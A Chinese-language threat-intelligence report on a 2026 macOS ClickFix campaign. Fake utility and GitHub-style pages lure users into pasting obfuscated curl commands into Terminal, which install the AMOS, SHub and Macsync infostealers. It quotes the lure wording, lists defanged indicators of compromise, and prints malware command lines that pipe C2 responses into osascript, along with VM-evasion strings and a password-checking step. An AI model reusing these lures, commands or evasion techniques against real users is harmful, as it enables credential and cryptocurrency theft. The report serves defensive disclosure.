# [事件] macOS ClickFix网页诱骗打开Terminal粘贴curl命令并弹helper假密码框

* **攻击类型**：跨平台 macOS ClickFix 终端命令诱导（仿冒实用工具教程/磁盘优化/GitHub 下载页诱骗打开 Terminal 粘贴 Base64/Gzip 混淆 `curl` 管道命令 + 假 `"helper"` 系统密码弹窗窃密与提权持久化）投递 AMOS、SHub Stealer 及 Macsync 等信息窃密器
* **活跃时间与地区**：2026 年 1 月底至 2026 年 5 月（Helper 变体始于 2026 年 1 月底至 2 月；Loader 变体自 2026 年 2 月起活跃；Script 变体于 2026 年 4 月捕获；微软于 2026 年 5 月 6 日披露）；面向全球 macOS 用户（落地页提供英语、日语等多语种版本；Loader 分支内置俄罗斯/CIS 键盘布局检测作为自停开关 `cis_blocked`）
* **涉事软件与样本**：
  * **伪装载体与诱骗平台**：仿冒 macOS 磁盘清理、系统优化教程及 GitHub `"Download for macOS"` 页面，依托独立域名及 Squarespace、Craft（`macclean[.]craft[.]me`）、Medium 等用户内容平台分发
  * **恶意家族**：Atomic macOS Stealer（AMOS）、SHub Stealer、Macsync Stealer；替换的木马化加密钱包应用包括 `Ledger Wallet.app`（`app.zip`）、`Trezor Suite.app`（`apptwo.zip`）与 `Exodus.app`（`appex.zip`）
  * **持久化与驻留路径**：
    * Loader 分支：`~/Library/Application Support/Google/GoogleUpdate.app/Contents/MacOS/GoogleUpdate`（Microsoft Defender 检出 `Trojan:MacOS/SuspMalScript`）与 `~/LaunchAgents/com.google.keystone.agent.plist`
    * Script 分支：`~/Library/LaunchAgent/com.<random name>.plist`（文档 IOC 亦列 `~/Library/LaunchAgents/com.<random value>.plist`）
    * Helper（AMOS）分支：`/tmp/helper`、`/tmp/update`、隐藏后门 `~/.mainhelper`、守护脚本 `~/.agent`、临时清单 `/tmp/starter` 与系统级 `/Library/LaunchDaemons/com.finder.helper.plist`
  * **ClickFix 分发域名**：`cleanmymacos[.]org`、`mac-storage-guide.squarespace[.]com`、`claudecodedoc[.]squarespace[.]com`、`domenpozh[.]net`、`macos-disk-space[.]medium[.]com`、`macclean[.]craft[.]me`、`apple-mac-fix-hidden[.]medium[.]com`
  * **各分支载荷、C2 与外传基础设施**：
    * Loader 分支 C2（节选）：`rapidfilevault4[.]sbs`、`coco-fun2[.]com`、`nitlebuf[.]com`、`yablochnisok[.]com`、`dialerformac[.]com`、`swift-sh[.]com` 等（完整 60+ 域名清单见微软原文 IOC；心跳接口 `<C2 domain>/api/bot/heartbeat`，数据回传 `<C2 domain>/api/debug/event` 与 `<C2 domain>/gate/chunk`）
    * Script 分支 URL 与 C2：`hxxps://cauterizespray[.]icu/script[.]sh`、`hxxps://enslaveculprit[.]digital/script[.]sh`、`hxxps://resilientlimb[.]icu/script[.]sh`、`hxxps://thickentributary[.]digital/script[.]sh`、`hxxp://paralegalmustang[.]icu/script[.]sh`、`hxxps://round5on[.]digital/script[.]sh`、`hxxps://qjywvkbl[.]degassing-mould[.]digital`、`hxxps://zg5mkr7q[.]apexharvestor[.]digital`、`hxxps://kvrnjr30[.]apexharvestor[.]digital`、`hxxps://yygp4pdh[.]apexharvestor[.]digital`、`0x666[.]info`、`honestly[.]ink`、`95.85.251[.]177`、`pla7ina[.]cfd`、`play67[.]cc`、Telegram 回退发现通道 `hxxps://t[.]me/ax03bot`（外传接口 `<C2>/upload.php`）
    * Helper / Update 分支：`rvdownloads[.]com`、`famiode[.]com`、`contatoplus[.]com`、`reachnv[.]com`、`vagturk[.]com`、`futampako[.]com`、`octopox[.]com` 等；数据外传 `/contact` 端点 `138.124.93[.]32`、`168.100.9[.]122`、`199.217.98[.]33`、`38.244.158[.]103`、`38.244.158[.]56`、`92.246.136[.]14`、`avipstudios[.]com`、`joytion[.]com`、`laislivon[.]com`、`mpasvw[.]com`、`lakhov[.]com`；持久化 Bot C2 `45.94.47[.]204`（`hxxp://45.94.47[.]204/api/`）及托管域名 `wusetail[.]com`、`aforvm[.]com`、`ouilov[.]com`、`malext[.]com`、`rebidy[.]com`
  * **样本 SHA-256 哈希**：
    * `9d2da07aa6e7db3fbc36b36f0cfd74f78d5815f5ba55d0f0405cdd668bd13767`
    * `7ca42f1f23dbdc9427c9f135815bb74708a7494ea78df1fbc0fc348ba2a161ae`
    * `241a50befcf5c1aa6dab79664e2ba9cb373cc351cb9de9c3699fd2ecb2afab05`
    * `522fdfaff44797b9180f36c654f77baf5cdeaab861bbf372ccfc1a5bd920d62e`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（借排障指南与高仿下载页绕过 Gatekeeper）

* **行为序列与强迫交互**：
  1. 针对早期投递 `.dmg` 镜像易触发 macOS Gatekeeper 代码签名与公证检查的瓶颈，攻击者自 2026 年初起全面转向无安装包化的 ClickFix 终端命令诱导：通过独立域名（如 `domenpozh[.]net`、`cleanmymacos[.]org`）、Squarespace 站点（`mac-storage-guide.squarespace[.]com` 提供英文及日语等多语种页面）、Craft 笔记页（`macclean[.]craft[.]me`）及 Medium 排障博文（`macos-disk-space[.]medium[.]com`）精准吸引寻找 macOS 磁盘清理、系统优化或软件安装方法的用户。
  2. 页面常仿冒 GitHub 发布界面或系统工具官网，标注绿色 `"Verified Publisher"` 徽章以降低警惕，并将“通过单行终端命令安装/修复”包装为面向高级用户的快捷安装方式。
* **真实诱骗原话 / 界面文案**：

> **【仿冒 GitHub 下载页标题与验证徽章（`domenpozh[.]net`）】**
> * `"Download for macOS"`（macOS 版下载）
> * `"Verified Publisher"`（已验证发布者）
> * `"Terminal installation"` / `"Advanced users can perform installation with a single terminal command."`（终端安装 / 高级用户可通过单条终端命令完成安装。）

![阶段 1 实景（报告原图）：domenpozh[.]net 仿冒 GitHub macOS 下载页面引导用户复制终端命令并按图开启 Terminal 执行](../assets/report_screenshots/p4_cf/www-microsoft-com-4fc8e42fed_78d1923b.png)

#### 阶段 2：端内强迫交互（诱导 Spotlight 启动 Terminal 粘贴执行 `curl` 管道）

* **行为序列与强迫交互**：
  1. 网页提供带「Copy」按钮的输入框或展示 Base64 编码命令文本，同时附上包含 Terminal 窗口实拍示意图的图文教程，逐步指导受害者按 `Command (⌘) + Space` 打开 Spotlight 搜索、输入 `"Terminal"` 并回车启动终端、粘贴命令并按 `"Return"` 执行，且预先铺垫“输入设备密码以确认安装”。
  2. 一旦用户在 Terminal 中粘贴回车，系统绕过 Finder/Gatekeeper 对 `.app` 包的拦截，直接由 `curl` 或管道流式拉取远端脚本并经 Base64 解码、Gunzip 解压后交由 `zsh`/`eval` 或 `osascript` 执行，分三条基础架构路径演进：
     * **Loader 分支（SHub Stealer）**：`curl` 拉取二阶段 `zsh` 加载器，采集键盘区域、主机名、OS 版本与公网 IP；若检测到俄罗斯/CIS 键盘布局则回传 `cis_blocked` 并终止；否则回传 `loader_requested` 并通过 `osascript` 在内存中直接运行远程 AppleScript。
     * **Script 分支**：无磁盘落地直接流式运行 `script.sh`，并写入 `~/Library/LaunchAgent/com.<random name>.plist`；持久化 AppleScript 轮询硬编码域名（如 `0x666[.]info`）发送 POST `"check"`，若全军覆没则访问 `hxxps://t[.]me/ax03bot` 从 `<span dir="auto">` 提取备用 C2，最后执行 `curl -s -X POST <C2_URL> ... | osascript` 纯内存执行下发模块。
     * **Helper 分支（AMOS）**：一阶段脚本解码并 Gunzip 解压后从远端下载 Mach-O 可执行文件至 `/tmp/helper`（2026 年 2 月后变体改用 `/tmp/update`），去除隔离扩展属性并赋予可执行权限后运行；其 AppleScript 加载器通过 `system_profiler` 检查 QEMU、VMware、KVM 及 `"Chip: Unknown"`、`"Intel Core 2"`、`"Virtual Machine"`、`"VirtualMac"` 等虚拟化特征，命中即退出。
* **真实诱骗原话 / 界面文案**：

> **【页面分步引导启动 Terminal 并输入设备密码文案（`domenpozh[.]net`）】**
> * `"How to open Terminal on Mac"`（如何在 Mac 上打开终端）
> * `"1. Press Command (⌘) + Space to open Spotlight Search."`（1. 按下 Command (⌘) + Space 打开聚焦搜索。）
> * `"2. Type "Terminal" and press Return to launch it."`（2. 输入 "Terminal" 并按 Return 启动。）
> * `"3. Once the Terminal window is open, you can proceed with the steps below."`（3. 终端窗口打开后，即可按以下步骤继续。）
> * `"Installation via Terminal command"`（通过终端命令安装）
> * `"1. Copy the installation command above."`（1. 复制上方的安装命令。）
> * `"2. Open the terminal on your device and paste the command, then press the "Return" button."`（2. 打开设备上的终端并粘贴命令，然后按下 "Return" 键。）
> * `"3. Enter your device password and confirm the installation."`（3. 输入您的设备密码并确认安装。）

#### 阶段 3：假 `"helper"` 系统密码框诱骗与 `dscl` 本地口令校验

* **行为序列与强迫交互**：
  1. 在 Loader 分支（SHub Stealer）与 Helper 分支（AMOS）中，脚本通过系统弹窗伪装需要安装 `"helper"` 辅助组件，诱骗受害者输入 macOS 登录密码。
  2. 恶意脚本随后在后台调用原生目录服务工具 `dscl . -authonly <username>` 对用户输入的密码进行本地真伪核验（若错误则持续提示，直至拿到正确口令）；验证通过后立即向 C2 上报 `password_obtained` 事件，并借助该口令进一步执行高权限持久化操作。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 恶意 AppleScript 在端内弹窗提示目标用户输入登录密码，借口正在安装名为 `"helper"` 的系统辅助工具（原文："It prompts the target user to enter their password, pretending to install a 'helper' utility."）。

#### 阶段 4：钥匙串/钱包窃密、木马化替换与 LaunchDaemon 驻留控制

* **行为序列与强迫交互**：
  1. **敏感资产打包窃取**：SHub Stealer（暂存目录 `/tmp/shub_<random ID>/`）与 AMOS（暂存目录 `/tmp/<random ID>/` 及 `/tmp/out.zip`）批量收集 macOS 钥匙串数据库、Chromium 系浏览器凭证/Cookie/自动填充、iCloud 账户数据、备忘录、Telegram 数据、媒体文件及 2 MB 以下本地文档（`txt`、`pdf`、`docx`、`wallet`、`key`、`keys`、`kdbx`、`seed` 等存入 `FileGrabber`），并扫描 MetaMask、Phantom、Electrum、Coinomi、Exodus、Atomic、Wasabi、Ledger Live、Monero、Bitcoin、Litecoin、DashCore、Trezor_Suite、Sparrow 等十余款钱包数据打包 POST 外传至 `<C2>/gate/chunk`、`<C2>/upload.php` 或 `<C2>/contact`，随后清理暂存目录销毁痕迹。
  2. **加密钱包木马化替换**：Loader 与 Helper 分支均直接下载篡改版应用包覆盖用户本机合法桌面钱包，包括 `Ledger Wallet.app`（`<C2>/zxc/app.zip`）、`Trezor Suite.app`（`<C2>/zxc/apptwo.zip`）与 `Exodus.app`（`<C2>/zxc/appex.zip`），令受害者在不知情下继续使用受控钱包进行签名转账。
  3. **持久化后门驻留**：
     * Loader 分支写入伪装成 Google 更新组件的 `GoogleUpdate` 及 `~/LaunchAgents/com.google.keystone.agent.plist`，每轮向 `/api/bot/heartbeat` 回传硬件标识并拉取 Base64 远程 Shell 指令执行。
     * Helper 分支在拿到密码提权后，从 `<C2>/zxc/kito` 下载第二阶段 Mach-O 后门 `~/.mainhelper`（连接 `hxxp://45.94.47[.]204/api/`），创建看门狗脚本 `~/.agent` 自动拉起崩溃进程，并借 `/tmp/starter` 写入 `/Library/LaunchDaemons/com.finder.helper.plist`（配置 `RunAtLoad` 与 `KeepAlive`，通过 `launchctl` 加载以 root 权限常驻运行）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外界面文案（持久化组件名称伪装为 `com.google.keystone.agent.plist`、`GoogleUpdate` 及 `com.finder.helper.plist`）。

---

### 真实样本静态逆向与代码对抗特征

* **Loader 分支侦察遥测与条件熔断逻辑**：
  * `zsh` 二阶段加载器对载荷依次执行 Base64 解码与 Gzip 解压后交由 `eval` 执行，采集键盘布局、主机名、系统版本与外网 IP 构造 JSON；若检测到俄罗斯/CIS 键盘布局则向服务端上报 `cis_blocked` 并立即退出，否则上报 `loader_requested` 并通过 `osascript` 内存运行远端 AppleScript。
* **Script 分支双通道 C2 发现与无文件管道执行**：
  * AppleScript 将自身字符串以字符编码拼接（character ID concatenation）方式混淆，持久化保存于 `~/Library/LaunchAgent/com.<random name>.plist`；运行后使用 Safari/Chrome UA 探测候选地址：
  ```bash
  /usr/bin/curl -s -H "<User-Agent>" -d "check" --connect-timeout 5 --max-time 10 <candidate_url>
  ```
  * 若硬编码站点全部失联，则请求 `hxxps://t[.]me/ax03bot` 并利用 `sed` 从页面 `<span dir="auto">` 标签提取隐藏服务端地址，随后直接将响应流管道送入 `osascript` 内存执行：
  ```bash
  curl -s -X POST <C2_URL> -H "<User-Agent>" -d "<txid>&module" | osascript
  ```
* **Helper 分支（AMOS）数组减法混淆与虚拟化检测门控**：
  * AppleScript 加载器采用数组减法混淆隐藏字符串，先调用 `system_profiler` 检测硬件与内存信息，匹配 `QEMU`、`VMware`、`KVM`、`Chip: Unknown`、`Intel Core 2`、`Virtual Machine`、`VirtualMac` 即中止运行。
  * 本地口令核验调用 `dscl . -authonly <username>`，持久化利用 `launchctl` 加载 `/Library/LaunchDaemons/com.finder.helper.plist` 调用 `/bin/bash ~/.agent` 守护运行 `~/.mainhelper`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Microsoft Security Blog: ClickFix Uses Fake macOS Utilities Lures](https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers)
